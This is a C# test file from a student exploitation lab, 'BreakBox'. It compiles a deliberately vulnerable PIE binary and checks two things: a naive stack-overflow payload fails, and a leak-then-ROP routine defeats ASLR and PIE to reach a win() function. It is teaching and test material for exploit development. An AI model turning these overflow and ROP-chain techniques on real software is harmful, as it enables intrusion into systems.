// BreakBox. Written by Max-Anton Horvat. Complex Software Systems (S6).
// Signature 0x4D414836 = "MAH6" in ASCII (my initials + semester 6). I wrote this.

using Xunit;
using BreakBox.Forge;

namespace BreakBox.Forge.Tests;

// The honest proof of Phase 4, the insane top: canary + NX + PIE with ASLR, so every address is
// randomised each run and nothing can be hardcoded. A payload built from the static image offsets does
// not work; the exploit must LEAK a live return address, compute the image base, turn win() and the
// gadgets into runtime addresses, and only then fire the ROP chain. This compiles a real static-PIE
// binary and runs that full leak-compute-ROP workflow. Linux + binutils only, so it skips elsewhere.
public class AslrPieIntegrationTests
{
    private static bool NativeHostReady() =>
        OperatingSystem.IsLinux() && NativeTools.Available("gcc", "nm", "objdump");

    [SkippableFact]
    [Trait("native", "gcc")]
    public void A_hardcoded_payload_fails_because_pie_moved_everything()
    {
        Skip.IfNot(NativeHostReady(), "needs a Linux host with gcc + nm + objdump");
        using var work = new TempDir();

        var t = new TargetForge(new GccCompiler()).Build("seed-pie", work.Root, Mitigation.AslrPie);

        // Treat win()'s image offset as if it were an absolute address (the Phase 1-3 assumption). Under
        // PIE that offset is nowhere near where win() actually lives, so this cannot print the flag.
        var naive = new byte[t.ReturnOffset + 8];
        Array.Fill(naive, (byte)'A', 0, t.ReturnOffset);
        Pwn.P64(t.WinAddress).CopyTo(naive, t.ReturnOffset);

        var (output, _) = Pwn.RunOnce(t.ElfPath, naive);
        Assert.DoesNotContain(t.Flag, output);
    }

    [SkippableFact]
    [Trait("native", "gcc")]
    public void Leak_compute_then_rop_defeats_aslr_and_pie()
    {
        Skip.IfNot(NativeHostReady(), "needs a Linux host with gcc + nm + objdump");
        using var work = new TempDir();

        var t = new TargetForge(new GccCompiler()).Build("seed-pie", work.Root, Mitigation.AslrPie);
        Assert.NotNull(t.CanaryOffset);
        Assert.NotNull(t.MainReturnOffset);          // the image offset the leak is measured against
        Assert.Equal(2, t.GadgetAddresses.Count);

        var won = Pwn.LeakComputeRop(t);

        Assert.True(won, "leak the base, compute runtime addresses, then ROP should reach win()");
    }
}
